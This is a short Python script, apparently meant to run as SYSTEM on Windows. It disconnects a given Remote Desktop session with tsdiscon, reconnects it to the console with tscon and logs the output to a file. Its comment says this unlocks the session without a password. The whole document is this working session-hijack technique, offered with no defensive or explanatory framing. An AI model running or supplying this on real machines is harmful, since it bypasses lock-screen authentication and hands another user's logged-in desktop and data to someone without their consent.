# as SYSTEM: leaves the session and comes back to it, which unlocks it without a password
import subprocess, sys, time
n = sys.argv[1]; r = [subprocess.run(["tsdiscon", n], capture_output=True, text=True)]; time.sleep(3)
r.append(subprocess.run(["tscon", n, "/dest:console"], capture_output=True, text=True)); open(r"C:\\t\\unlock.txt", "w").write(repr(r))
